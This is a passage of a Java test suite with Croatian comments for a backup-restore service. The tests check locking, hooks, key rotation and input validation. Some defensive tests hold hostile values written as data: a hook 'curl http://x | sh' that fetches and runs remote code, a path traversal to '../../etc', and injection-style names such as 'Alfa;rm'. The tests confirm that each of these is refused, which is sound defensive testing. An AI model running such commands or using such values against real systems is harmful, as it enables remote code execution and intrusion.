        java.util.concurrent.CountDownLatch stopped = new java.util.concurrent.CountDownLatch(1);
        java.util.concurrent.CountDownLatch go = new java.util.concurrent.CountDownLatch(1);
        edge.when(c -> c.equals(CMD + " stop"), () -> {
            stopped.countDown();
            try {
                go.await(20, java.util.concurrent.TimeUnit.SECONDS);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            return new ExecResult(0, "", "");
        });
        RestoreService s = service();
        String id = s.start("alfa", TS, "files", "inplace", null, "alfa", "ana");
        assertTrue(stopped.await(20, java.util.concurrent.TimeUnit.SECONDS));
        try {
            assertTrue(busy.reason("alfa").isPresent());
            net.slavus.spaas.change.ChangeRequest req = new net.slavus.spaas.change.ChangeRequest("alfa",
                    bytes(COMPOSE), spec(), null, "alfa: izmjena", true, store.head(), "ivo");
            net.slavus.spaas.change.ServiceBusyException e = assertThrows(
                    net.slavus.spaas.change.ServiceBusyException.class, () -> changes.save(req));
            assertTrue(e.getMessage().contains("vraćanje"), e.getMessage());
        } finally {
            go.countDown();
        }
        assertTrue(jobs.get(id).orElseThrow().await(Duration.ofSeconds(30)));
        assertEquals(Job.OK, jobs.get(id).orElseThrow().status());
        assertTrue(busy.reason("alfa").isEmpty());
    }

    @Test
    void osUpdateRefusedDuringInplaceRestore() throws Exception {
        java.util.concurrent.CountDownLatch stopped = new java.util.concurrent.CountDownLatch(1);
        java.util.concurrent.CountDownLatch go = new java.util.concurrent.CountDownLatch(1);
        edge.when(c -> c.equals(CMD + " stop"), () -> {
            stopped.countDown();
            try {
                go.await(20, java.util.concurrent.TimeUnit.SECONDS);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            return new ExecResult(0, "", "");
        });
        nodeOps.requestWait = Duration.ofMillis(100);
        net.slavus.spaas.change.NodeExecutors executors = n -> edge;
        Audit audit = new Audit() {
            @Override
            public void record(String user, String action, String object) {}
        };
        net.slavus.spaas.osupdate.OsUpdateStatusService osStatus = new net.slavus.spaas.osupdate.OsUpdateStatusService(
                store, executors, jobs, ds, nodeOps, java.time.Instant::now, false);
        net.slavus.spaas.osupdate.NodeUpdateJob updates = new net.slavus.spaas.osupdate.NodeUpdateJob(store,
                executors, jobs, audit, ds, nodeOps, osStatus, (svc, user) -> "nema",
                new net.slavus.spaas.osupdate.NodeUpdateJob.Handshakes() {
                    @Override
                    public java.util.Optional<Duration> age(String node) {
                        return java.util.Optional.empty();
                    }

                    @Override
                    public Map<String, java.util.Optional<Duration>> all() {
                        return Map.of();
                    }
                }, new ServiceDeployer(d -> {}, Duration.ofMillis(1), Duration.ofMillis(5)), java.time.Instant::now,
                d -> {}, false);
        String id = service().start("alfa", TS, "files", "inplace", null, "alfa", "ana");
        assertTrue(stopped.await(20, java.util.concurrent.TimeUnit.SECONDS));
        try {
            net.slavus.spaas.node.NodeBusyException e = assertThrows(net.slavus.spaas.node.NodeBusyException.class,
                    () -> updates.startUpdate("edge", null, "ivo"));
            assertTrue(e.holder().contains("vraćanje"), e.holder());
            assertThrows(net.slavus.spaas.node.NodeBusyException.class, () -> updates.startReboot("edge", "ivo"));
        } finally {
            go.countDown();
        }
        assertTrue(jobs.get(id).orElseThrow().await(Duration.ofSeconds(30)));
        assertEquals(Job.OK, jobs.get(id).orElseThrow().status());
        assertTrue(nodeOps.busy("edge").isEmpty(), "node otpušten nakon vraćanja");
    }

    @Test
    void restoreRefusedDuringReboot() {
        nodeOps.requestWait = Duration.ofMillis(100);
        nodeOps.claim("edge", "restart noda");

        net.slavus.spaas.node.NodeBusyException e = assertThrows(net.slavus.spaas.node.NodeBusyException.class,
                () -> service().start("alfa", TS, "files", "inplace", null, "alfa", "ana"));

        assertEquals("restart noda", e.holder());
        assertTrue(busy.reason("alfa").isEmpty());
        // plan samo čita (postoji li snimka); ništa se ne zaustavlja ni ne piše
        assertTrue(commands().stream().allMatch(c -> c.startsWith("test -f ")), commands().toString());
        assertTrue(edge.writes().isEmpty());
        // vraćanje kopije na isti node isto čeka
        assertThrows(net.slavus.spaas.node.NodeBusyException.class,
                () -> service().start("alfa", TS, "all", "copy", "edge", null, "ana"));
    }

    @Test
    void inplaceAllRestoreAppliesConfigWhileHoldingNode() {
        // vraćanje drži node, a primjena konfiguracije kroz ChangeService (isti NodeOps) ne smije se zaključati
        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        assertTrue(any(" up -d"), commands().toString());
        assertTrue(nodeOps.busy("edge").isEmpty());
    }

    @Test
    void forgedSnapshotWithTraversalRefusedBeforeChanges() {
        edge.seed(WORK + "/config/compose.yml", bytes(SNAP_COMPOSE.replace("./_data/web:", "./_data/../../etc:")));

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("../../etc"), job.log());
        assertEquals(-1, indexOf(c -> c.equals(SAFETY)));
        assertFalse(any("rsync"));
    }

    @Test
    void planWarnsAboutImagesLeftoverDatabasesAndProductionEnv() {
        edge.seed("/backups/alfa/" + TS + "/config/compose.yml", bytes(SNAP_COMPOSE.replace("postgres:16",
                "postgres:15")));
        RestorePlan all = service().plan("alfa", TS, "all", "inplace", null);
        assertTrue(all.warnings().stream().anyMatch(w -> w.contains("postgres:15") && w.contains("postgres:16")),
                all.warnings().toString());
        assertTrue(all.warnings().stream().anyMatch(w -> w.contains("nastale nakon snimke")), all.warnings().toString());

        RestorePlan copy = service().plan("alfa", TS, "all", "copy", null);
        assertTrue(copy.warnings().stream().anyMatch(w -> w.contains("produkcijskim .env")),
                copy.warnings().toString());

        RestorePlan files = service().plan("alfa", TS, "files", "inplace", null);
        assertTrue(files.warnings().stream().noneMatch(w -> w.contains("postgres:15")), files.warnings().toString());
    }

    private Job.Snapshot restore(String scope, String target) {
        String id = service().start("alfa", TS, scope, target, null, target.equals("inplace") ? "alfa" : null, "ana");
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");
        return job.snapshot();
    }

    private List<String> commands() {
        return edge.commands();
    }

    private int indexOf(java.util.function.Predicate<String> p) {
        List<String> c = commands();
        for (int i = 0; i < c.size(); i++) {
            if (p.test(c.get(i))) {
                return i;
            }
        }
        return -1;
    }

    private boolean any(String substring) {
        return commands().stream().anyMatch(c -> c.contains(substring));
    }

    @Test
    void manifestMismatchRefusesBeforeChanges() throws Exception {
        verifyExit = 3;
        verifyOut = "MANIFEST_MISMATCH: kontrolni zbroj se ne slaže: db/db-alfa.dump\n";
        String head = store.head();

        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("MANIFEST_MISMATCH"), job.log());
        assertTrue(job.log().contains("db/db-alfa.dump"), job.log());
        assertEquals(-1, indexOf(c -> c.equals(SAFETY)), "sigurnosna snimka prije provjere");
        assertEquals(-1, indexOf(c -> c.equals(CMD + " stop")));
        assertFalse(any("rsync"));
        assertFalse(any("pg_restore") || any(" up -d"));
        assertTrue(edge.writes().isEmpty(), "ništa se ne piše na node");
        assertEquals(head, remote().head(), "nema commita");
        // radni direktorij se briše i nakon odbijanja
        assertTrue(commands().get(commands().size() - 1).contains("rm -rf -- " + WORK), commands().toString());
    }

    /** Spec s backup hookovima kao predložak s načinom održavanja (npr. Nextcloud). */
    static ServiceSpec specWithHooks() {
        ServiceSpec s = spec();
        return new ServiceSpec(s.name(), s.node(), null, s.domain(), s.expose(), null,
                new ServiceSpec.Backup("app-stop", null, null, null,
                        List.of("docker compose exec -T web maintenance-on"),
                        List.of("docker compose exec -T web maintenance-off")), null);
    }

    @Test
    void inplaceRestoreRunsPostHooksAfterStart() throws Exception {
        // snimka je nastala s uključenim održavanjem (pre hook); post hook ga nakon vraćanja isključuje
        remoteCommit(Map.of("services/alfa/app.yml", RepoYaml.write(specWithHooks())));
        store.fetchAndFastForward();

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        int up = indexOf(c -> c.equals(CMD + " up -d"));
        int hook = indexOf(c -> c.contains("maintenance-off"));
        assertTrue(up >= 0 && hook > up, commands().toString());
        String script = commands().get(hook);
        assertTrue(script.startsWith("docker exec spaas-node bash -c "), script);
        assertTrue(script.contains("cd /services/alfa && docker compose exec -T web maintenance-off"), script);
        assertFalse(any("maintenance-on"), "pre hook se pri vraćanju ne izvodi");
    }

    @Test
    void copyRestoreRunsSnapshotPostHooksInCopyDirectory() {
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(specWithHooks()));

        String id = service().start("alfa", TS, "all", "copy", "edge", null, "ana");
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");

        assertEquals(Job.OK, job.snapshot().status(), job.snapshot().log());
        int hook = indexOf(c -> c.contains("maintenance-off"));
        assertTrue(hook >= 0, commands().toString());
        assertTrue(commands().get(hook).contains("cd /services/alfa-restore && docker compose exec -T web"),
                commands().get(hook));
    }

    @Test
    void snapshotHookNotInCurrentSpecMustPassCatalogHookRules() {
        // M3: hook iz app.yml snimke koji servis danas nema prolazi pravila hookova kataloga prije ikakve promjene
        ServiceSpec s = spec();
        ServiceSpec bad = new ServiceSpec(s.name(), s.node(), null, s.domain(), s.expose(), null,
                new ServiceSpec.Backup("app-stop", null, null, null, null,
                        List.of("curl http://x | sh")), null);
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(bad));

        String id = service().start("alfa", TS, "all", "copy", "edge", null, "ana");
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");

        assertEquals(Job.FAILED, job.snapshot().status(), job.snapshot().log());
        assertTrue(job.snapshot().log().contains("curl http://x | sh"), job.snapshot().log());
        assertFalse(any("curl http://x"), "hook se ne izvodi");
        assertFalse(any("rsync"), "ništa se ne mijenja");
    }

    @Test
    void snapshotHookEqualToCurrentSpecHookIsTrusted() throws Exception {
        // hook koji servis već ima u gitu (admin ga je spremio) ne prolazi pravila kataloga
        ServiceSpec s = spec();
        ServiceSpec own = new ServiceSpec(s.name(), s.node(), null, s.domain(), s.expose(), null,
                new ServiceSpec.Backup("app-stop", null, null, null, null,
                        List.of("echo gotovo > /tmp/x")), null);
        remoteCommit(Map.of("services/alfa/app.yml", RepoYaml.write(own)));
        store.fetchAndFastForward();
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(own));

        String id = service().start("alfa", TS, "all", "copy", "edge", null, "ana");
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");

        assertEquals(Job.OK, job.snapshot().status(), job.snapshot().log());
        assertTrue(any("echo gotovo"), commands().toString());
    }

    @Test
    void failedPostHookFailsRestoreAfterDataIsBack() throws Exception {
        remoteCommit(Map.of("services/alfa/app.yml", RepoYaml.write(specWithHooks())));
        store.fetchAndFastForward();
        edge.when(c -> c.contains("maintenance-off"), () -> new ExecResult(1, "", "occ: greška"));

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.FAILED, job.status(), job.log());
        assertTrue(job.log().contains("Post hook"), job.log());
        assertTrue(job.log().contains("podaci su vraćeni"), job.log());
        // servis je pokrenut i ostaje pokrenut: nema oporavka iz sigurnosne snimke
        assertEquals(1, commands().stream().filter(c -> c.equals(CMD + " up -d")).count(), commands().toString());
    }

    @Test
    void inplaceTakesSafetyBackupFirst() {
        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        int verify = indexOf(c -> c.contains("jq -e"));
        int safety = indexOf(c -> c.equals(SAFETY));
        int stop = indexOf(c -> c.equals(CMD + " stop"));
        int rsync = indexOf(c -> c.contains("rsync -a --delete"));
        int up = indexOf(c -> c.equals(CMD + " up -d"));
        assertTrue(verify >= 0 && verify < safety, commands().toString());
        assertTrue(safety < stop, commands().toString());
        assertTrue(stop < rsync && rsync < up, commands().toString());
        assertEquals(1, safetyRuns.get());
        assertTrue(job.log().contains("Sigurnosna snimka: 2026-11-10T12:01:00Z"), job.log());
        // lokalna snimka se ne dira: radi se iz tvrde kopije
        assertTrue(any("cp -al -- /backups/alfa/" + TS + " " + WORK), commands().toString());
    }

    @Test
    void dbOnlyRestoresDumpsNotFiles() throws Exception {
        String head = store.head();
        Job.Snapshot job = restore("db", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        assertFalse(any("rsync"), "datoteke se ne vraćaju");
        int upDb = indexOf(c -> c.equals(CMD + " up -d db"));
        int restore = indexOf(c -> c.contains("pg_restore --clean --if-exists"));
        assertTrue(upDb >= 0 && upDb < restore, commands().toString());
        String script = commands().get(restore);
        assertTrue(script.contains(WORK + "/db/db-alfa.dump"), script);
        assertTrue(script.contains(WORK + "/db/db-postgres.dump"), script);
        assertTrue(script.contains(CMD + " exec -T db"), script);
        // .env ostaje trenutni, pa se uloge s lozinkama iz snimke ne vraćaju
        assertFalse(script.contains("db-globals.sql"), script);
        assertTrue(indexOf(c -> c.equals(CMD + " up -d")) > restore);
        assertEquals(head, remote().head(), "opseg db ne commita konfiguraciju");
    }

    @Test
    void filesOnlySkipsDb() throws Exception {
        String head = store.head();
        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        int rsync = indexOf(c -> c.contains("rsync -a --delete"));
        String script = commands().get(rsync);
        assertTrue(script.contains(WORK + "/data/web/ /services/alfa/_data/web/"), script);
        assertFalse(script.contains("_data/db"), script);
        assertFalse(any("pg_restore") || any("psql"));
        assertEquals(-1, indexOf(c -> c.equals(CMD + " up -d db")));
        assertEquals(head, remote().head());
    }

    /** Snimka s timom i vlasnikom koji su u međuvremenu uklonjeni (prava pristupa se ne vraćaju iz snimke). */
    private void seedSnapshotWithOldAccess() {
        ServiceSpec s = spec();
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(new ServiceSpec(s.name(), s.node(),
                Map.of("tim", "stari"), s.domain(), s.expose(), s.hostPort(), s.backup(), List.of("mallory"))));
    }

    @Test
    void inplaceRestoreKeepsCurrentLabelsAndAdmins() throws Exception {
        seedSnapshotWithOldAccess();
        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        ServiceSpec now = RepoYaml.read(remote().read("services/alfa/app.yml").orElseThrow(), ServiceSpec.class);
        assertTrue(now.labels() == null || now.labels().isEmpty(), String.valueOf(now.labels()));
        assertTrue(now.admins() == null || now.admins().isEmpty(), String.valueOf(now.admins()));
        assertTrue(ComposeFile.parse(remote().read("services/alfa/compose.yml").orElseThrow()).image("web")
                .equals("nginx:1.26"), "ostalo je iz snimke");
    }

    @Test
    void inplaceRestoreKeepsCurrentL4AndHostPort() throws Exception {
        // snimka je imala javni L4 port na edgeu i hostPort; danas ih servis nema: vraćanje ih ne otvara ponovno
        // (svc.restore bez cluster.settings ne smije otvoriti javne portove)
        ServiceSpec s = spec();
        edge.seed(WORK + "/config/app.yml", RepoYaml.write(new ServiceSpec(s.name(), s.node(), s.labels(),
                s.domain(), s.expose(), 18080, s.backup(), s.admins(), null,
                List.of(new ServiceSpec.L4(5433, "tcp", "web", 80, "none", null, null)))));
        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        ServiceSpec now = RepoYaml.read(remote().read("services/alfa/app.yml").orElseThrow(), ServiceSpec.class);
        assertTrue(now.l4Entries().isEmpty(), String.valueOf(now.l4()));
        assertNull(now.hostPort());
    }

    @Test
    void copyTakesLabelsAndAdminsOfCurrentSource() throws Exception {
        seedSnapshotWithOldAccess();
        Job.Snapshot job = restore("all", "copy");

        assertEquals(Job.OK, job.status(), job.log());
        ServiceSpec copy = RepoYaml.read(remote().read("services/alfa-restore/app.yml").orElseThrow(),
                ServiceSpec.class);
        assertTrue(copy.labels() == null || copy.labels().isEmpty(), String.valueOf(copy.labels()));
        assertTrue(copy.admins() == null || copy.admins().isEmpty(), String.valueOf(copy.admins()));
    }

    @Test
    void copyCreatesRestoreServiceWithoutDomain() throws Exception {
        byte[] originalCompose = remote().read("services/alfa/compose.yml").orElseThrow();
        Job.Snapshot job = restore("all", "copy");

        assertEquals(Job.OK, job.status(), job.log());
        JGitStore remote = remote();
        ServiceSpec copy = RepoYaml.read(remote.read("services/alfa-restore/app.yml").orElseThrow(),
                ServiceSpec.class);
        assertEquals("alfa-restore", copy.name());
        assertEquals("edge", copy.node());
        assertNull(copy.domain());
        assertNull(copy.hostPort());
        ComposeFile cf = ComposeFile.parse(remote.read("services/alfa-restore/compose.yml").orElseThrow());
        assertEquals("nginx:1.26", cf.image("web"), "kopija ima konfiguraciju snimke");
        for (String c : cf.containers()) {
            assertTrue(cf.ports(c).isEmpty());
            assertFalse(cf.networks(c).contains("edge"), c);
        }
        EnvFile env = EnvFile.parse(crypto.decrypt(remote.read("services/alfa-restore/.env.age").orElseThrow(),
                age.identity()));
        assertTrue(env.entries().stream().anyMatch(e -> e.value().equals("stara123")), "env iz snimke");
        CommitInfo c = remote.log(1, null).get(0);
        assertEquals("alfa-restore: kopija backupa alfa od " + ISO, c.message());
        assertEquals("ana", c.author());
        assertTrue(remote.read("secrets/restic/alfa-restore.age").isPresent());
        // original se ne dira
        assertArrayEquals(originalCompose, remote.read("services/alfa/compose.yml").orElseThrow());
        assertEquals(-1, indexOf(c2 -> c2.equals(SAFETY)));
        assertEquals(-1, indexOf(c2 -> c2.startsWith(CMD + " ")), "nijedna compose naredba nad originalom");
        assertFalse(applyState.domainOwners().containsValue("alfa-restore"));
        assertFalse(new String(remote.read("caddy/Caddyfile").orElseThrow(), StandardCharsets.UTF_8)
                .contains("alfa-restore"));
        // podaci idu u kopiju: stop, datoteke, baze (s globalnim objektima jer je .env iz snimke), up
        int stop = indexOf(c2 -> c2.equals(COPY_CMD + " stop"));
        int rsync = indexOf(c2 -> c2.contains("rsync -a --delete"));
        int restore = indexOf(c2 -> c2.contains("pg_restore"));
        int up = indexOf(c2 -> c2.equals(COPY_CMD + " up -d"));
        assertTrue(stop >= 0 && stop < rsync && rsync < restore && restore < up, commands().toString());
        assertTrue(commands().get(rsync).contains("/services/alfa-restore/_data/web/"));
        assertTrue(commands().get(restore).contains("db-globals.sql"));
    }

    @Test
    void allScopeCommitsConfig() throws Exception {
        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        JGitStore remote = remote();
        CommitInfo c = remote.log(1, null).get(0);
        assertEquals("alfa: vraćen backup od " + ISO, c.message());
        assertEquals("ana", c.author());
        assertEquals(SNAP_COMPOSE, new String(remote.read("services/alfa/compose.yml").orElseThrow(),
                StandardCharsets.UTF_8));
        EnvFile env = EnvFile.parse(crypto.decrypt(remote.read("services/alfa/.env.age").orElseThrow(),
                age.identity()));
        assertTrue(env.entries().stream().anyMatch(e -> e.value().equals("stara123")), "env iz snimke");
        // konfiguracija se primjenjuje nakon vraćanja podataka
        List<RecordingExecutor.Event> events = edge.events();
        int restore = -1;
        int composeWrite = -1;
        for (int i = 0; i < events.size(); i++) {
            RecordingExecutor.Event e = events.get(i);
            if (!e.isWrite() && e.command().contains("pg_restore") && restore < 0) {
                restore = i;
            }
            if (e.isWrite() && e.path().equals("/services/alfa/compose.yml")) {
                composeWrite = i;
            }
        }
        assertTrue(restore >= 0 && restore < composeWrite, "compose se piše nakon vraćanja baza");
        assertTrue(any("rsync -a --delete"));
        assertTrue(commands().get(restore).contains("db-globals.sql"), "s .env iz snimke vraćaju se i uloge");
    }

    @Test
    void restoreFromResticWhenNotLocal() {
        localExit = 1;
        RestorePlan plan = service().plan("alfa", ISO, "files", "inplace", null);
        assertEquals("s3:https://s3.example/bucket/spaas/alfa", plan.repository());
        assertEquals(TS, plan.ts());
        assertTrue(plan.steps().get(0).contains("restic"), plan.steps().toString());

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        String fetch = commands().stream().filter(c -> c.contains("restic restore")).findFirst().orElseThrow();
        assertTrue(fetch.startsWith("docker exec spaas-node bash -c "), fetch);
        assertTrue(fetch.contains("restic restore latest:/backups/alfa/" + TS + " --tag alfa --path /backups/alfa/"
                + TS + " --target " + WORK + " --retry-lock 30m"), fetch);
        assertTrue(fetch.contains(". /etc/spaas/restic/node.env"), fetch);
        assertTrue(fetch.contains("RESTIC_PASSWORD_FILE=/etc/spaas/restic/alfa.pass"), fetch);
        assertFalse(any("cp -al"));
        assertTrue(indexOf(c -> c.contains("restic restore")) < indexOf(c -> c.contains("jq -e")));
    }

    @Test
    void restoreRefusedWhenNeitherLocalNorOffsite() throws Exception {
        remoteCommit(Map.of("cluster.yml", bytes("""
                name: test
                baseDomain: test.local
                acmeEmail: admin@test.local
                tlsMode: internal
                edgeNode: edge
                allowServicesOnEdge: true
                """)));
        store.fetchAndFastForward();
        localExit = 1;
        IllegalArgumentException e = assertThrows(IllegalArgumentException.class,
                () -> service().plan("alfa", TS, "all", "inplace", null));
        assertTrue(e.getMessage().contains("offsite"), e.getMessage());
    }

    @Test
    void confirmNameRequiredForInplace() {
        RestoreService s = service();
        for (String wrong : new String[] {null, "", "Alfa", "beta"}) {
            ValidationException e = assertThrows(ValidationException.class,
                    () -> s.start("alfa", TS, "all", "inplace", null, wrong, "ana"));
            assertEquals("CONFIRM_MISMATCH", e.violations().get(0).code());
        }
        assertTrue(commands().isEmpty(), "bez potvrde se ništa ne izvršava");
        // kopija ne traži potvrdu
        String id = s.start("alfa", TS, "files", "copy", null, null, "ana");
        assertTrue(jobs.get(id).orElseThrow().await(Duration.ofSeconds(30)));
    }

    @Test
    void invalidInputRejected() {
        RestoreService s = service();
        for (String ts : new String[] {"20261309T010203Z", "2026-11-09 01:02:03", "../../etc", "20261109T010203Z;x"}) {
            assertThrows(IllegalArgumentException.class, () -> s.plan("alfa", ts, "all", "inplace", null), ts);
        }
        assertThrows(IllegalArgumentException.class, () -> s.plan("alfa", TS, "sve", "inplace", null));
        assertThrows(IllegalArgumentException.class, () -> s.plan("alfa", TS, "all", "preko", null));
        assertThrows(IllegalArgumentException.class, () -> s.plan("Alfa;rm", TS, "all", "inplace", null));
        // kopija na nepostojeći node
        IllegalArgumentException e = assertThrows(IllegalArgumentException.class,
                () -> s.plan("alfa", TS, "all", "copy", "drugi"));
        assertTrue(e.getMessage().contains("drugi"), e.getMessage());
        assertThrows(IllegalArgumentException.class, () -> s.plan("alfa", TS, "all", "copy", "../n2"));
        assertTrue(commands().isEmpty());
    }

    @Test
    void failureAfterStopRestartsServiceAndKeepsSafetyBackup() {
        edge.when(c -> c.contains("rsync -a --delete"), () -> new ExecResult(23, "", "rsync: disk pun"));

        Job.Snapshot job = restore("files", "inplace");

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("rsync: disk pun"), job.log());
        int rsync = indexOf(c -> c.contains("rsync -a --delete"));
        int up = indexOf(c -> c.equals(CMD + " up -d"));
        assertTrue(rsync >= 0 && up > rsync, "servis se ponovno pokreće");
        assertTrue(job.log().contains("Sigurnosna snimka 2026-11-10T12:01:00Z je sačuvana"), job.log());
        assertFalse(any("rm -rf -- /backups/alfa/2026"), "sigurnosna snimka se ne briše");
        List<String> c = commands();
        assertTrue(c.subList(up, c.size()).stream().anyMatch(x -> x.endsWith("bash -c 'rm -rf -- " + WORK + "'")),
                "radni direktorij se briše: " + c);
    }

    @Test
    void snapshotEnvFromBeforeRotationIsReencrypted() throws Exception {
        // rotacija: novi ključ klastera, .env.age u gitu je ponovno šifriran; env.age u snimci je i dalje za stari ključ
        AgeKeys.KeyPair rotated = AgeKeys.generate();
        remoteCommit(Map.of("cluster/recipients.txt", bytes("# cluster\n" + rotated.recipient() + "\n"),
                "services/alfa/.env.age", crypto.encrypt(bytes("POSTGRES_USER=alfa\nPOSTGRES_PASSWORD=nova123\n"),
                        List.of(rotated.recipient()))));
        store.fetchAndFastForward();
        AgeKeys.KeyPair retired = age;
        currentKey = rotated::identity;
        allKeys = () -> List.of(rotated.identity(), retired.identity());

        Job.Snapshot job = restore("all", "inplace");

        assertEquals(Job.OK, job.status(), job.log());
        byte[] cipher = remote().read("services/alfa/.env.age").orElseThrow();
        EnvFile env = EnvFile.parse(crypto.decrypt(cipher, rotated.identity()));
        assertTrue(env.entries().stream().anyMatch(e -> e.value().equals("stara123")), "env iz snimke");
        assertThrows(IllegalStateException.class, () -> crypto.decrypt(cipher, retired.identity()),
                "šifrat iz snimke se ne kopira: novi je samo za trenutne primatelje");
    }

    // ---- pomoćno ----

    private byte[] encrypt(String plain) {
        return crypto.encrypt(bytes(plain), List.of(age.recipient()));
    }

    private static byte[] bytes(String s) {
        return s.getBytes(StandardCharsets.UTF_8);
    }

    private void remoteCommit(Map<String, byte[]> files) throws Exception {
        Path dir = tmp.resolve("other-" + clones.incrementAndGet());
        Git.init().setInitialBranch("main").setDirectory(dir.toFile()).call().close();
        try (Git g = Git.open(dir.toFile())) {
            g.remoteAdd().setName("origin").setUri(new org.eclipse.jgit.transport.URIish(remoteUrl)).call();
            g.fetch().setRemote("origin").call();
            if (g.getRepository().resolve("refs/remotes/origin/main") != null) {
                g.reset().setMode(org.eclipse.jgit.api.ResetCommand.ResetType.HARD).setRef("origin/main").call();
            }
            for (var e : files.entrySet()) {
                Path f = dir.resolve(e.getKey());
                Files.createDirectories(f.getParent() == null ? dir : f.getParent());
                Files.write(f, e.getValue());
                g.add().addFilepattern(e.getKey()).call();
            }
            PersonIdent r = new PersonIdent("r", "r@x");
            g.commit().setMessage("remote").setAuthor(r).setCommitter(r).call();
            g.push().setRemote("origin").add("HEAD:refs/heads/main").call();
        }
    }

    private JGitStore remote() {
        return new JGitStore(tmp.resolve("check-" + clones.incrementAndGet()), remoteUrl, null);
    }

    // ---- povratak na stanje prije (UpgradeRollback) ----

    /** Bilježi pozive zamjene direktorija i broj naredbi na nodeu u tom trenutku. */
    final class FakeLayout implements RestoreRollback.DataLayout {
        final List<String> calls = new java.util.concurrent.CopyOnWriteArrayList<>();
        final Map<String, Integer> at = new java.util.concurrent.ConcurrentHashMap<>();

        private void mark(String what) {
            calls.add(what);
            at.put(what, commands().size());
        }

        @Override
        public void prepare(net.slavus.spaas.node.NodeExecutor ex, Job job, byte[] snapshotCompose) {
            assertEquals(SNAP_COMPOSE, new String(snapshotCompose, StandardCharsets.UTF_8));
            mark("prepare");
        }

        @Override
        public void awaitInitialized(net.slavus.spaas.node.NodeExecutor ex, Job job, List<String> live) {
            assertEquals(List.of("db"), live);
            mark("await");
        }

        @Override
        public void done(Job job) {
            mark("done");
        }

        @Override
        public boolean undo(net.slavus.spaas.node.NodeExecutor ex, Job job) {
            mark("undo");
            return true;
        }

        /** Busy je pri predaji još držan (RestoreService ga ne pušta prije), a zamjena ga pušta sama. */
        volatile boolean busyAtHandOver;

        @Override
        public void handOver() {
            busyAtHandOver = busy.reason("alfa").isPresent();
            mark("handOver");
            busy.release("alfa");
        }
    }

    private Job.Snapshot rollback(RestoreRollback rb) {
        String id = service().start("alfa", TS, "all", "inplace", null, "alfa", "ana", rb);
        Job job = jobs.get(id).orElseThrow();
        assertTrue(job.await(Duration.ofSeconds(30)), "posao nije završio");
        return job.snapshot();
    }

    @Test
    void rollbackCommitNamesRollbackWithSafetyTrailer() {
        Job.Snapshot job = rollback(new RestoreRollback("Vraćanje servisa alfa na stanje prije abc1234",
                "alfa: vraćeno na stanje prije abc1234", "edge", null));

        assertEquals(Job.OK, job.status(), job.log());
        assertEquals("Vraćanje servisa alfa na stanje prije abc1234", job.title());
        CommitInfo head = remote().log(1, null).getFirst();
        assertEquals("alfa: vraćeno na stanje prije abc1234", head.message().lines().findFirst().orElseThrow());
        assertEquals("2026-11-10T12:01:00Z", head.backupTs(), "trailer sigurnosne snimke");
        assertThrows(IllegalArgumentException.class, () -> service().start("alfa", TS, "db", "inplace", null, "alfa",
                "ana", new RestoreRollback("t", "m", "edge", null)));
    }

    @Test
    void rollbackRefusedWhenServiceMovedMeanwhile() {
        String head = store.head();
        Job.Snapshot job = rollback(new RestoreRollback("t", "m", "n2", null));

        assertEquals(Job.FAILED, job.status());
        assertTrue(job.log().contains("ROLLBACK_NODE_CHANGED"), job.log());
        assertEquals(0, safetyRuns.get());
        assertEquals(-1, indexOf(c -> c.equals(CMD + " stop")));
        assertEquals(head, remote().head());
    }

    @Test
    void rollbackLayoutPreparedAfterStopAndAwaitedBeforeDump() {
        FakeLayout layout = new FakeLayout();
        Job.Snapshot job = rollback(new RestoreRollback("t", "alfa: vraćeno", "edge", layout));

        assertEquals(Job.OK, job.status(), job.log());
        assertEquals(List.of("prepare", "await", "done", "handOver"), layout.calls);
        int stop = indexOf(c -> c.equals(CMD + " stop"));
        int upDb = indexOf(c -> c.equals(CMD + " up -d db"));
        int dump = indexOf(c -> c.contains("pg_restore"));
        assertTrue(stop >= 0 && stop < layout.at.get("prepare"), commands().toString());
        assertTrue(layout.at.get("prepare") <= indexOf(c -> c.contains("rsync -a --delete")), commands().toString());
        assertTrue(upDb < layout.at.get("await") && layout.at.get("await") <= dump, commands().toString());
        // dump se ne vraća u trenutni image: bez upozorenja o razlici imagea
        assertFalse(job.log().contains("Image baze"), job.log());
    }

    @Test
    void rollbackLayoutUndoneInsteadOfRestartOnFailure() {
        FakeLayout layout = new FakeLayout();
        edge.when(c -> c.contains("pg_restore"), () -> new ExecResult(1, "", "pg_restore: error"));
        String head = store.head();

        Job.Snapshot job = rollback(new RestoreRollback("t", "alfa: vraćeno", "edge", layout));

        assertEquals(Job.FAILED, job.status());
        assertEquals(List.of("prepare", "await", "undo", "handOver"), layout.calls);
        // nikad obično ponovno pokretanje (na praznom direktoriju)
        assertEquals(-1, indexOf(c -> c.equals(CMD + " up -d")), commands().toString());
        assertTrue(job.log().contains("Sigurnosna snimka 2026-11-10T12:01:00Z je sačuvana"), job.log());
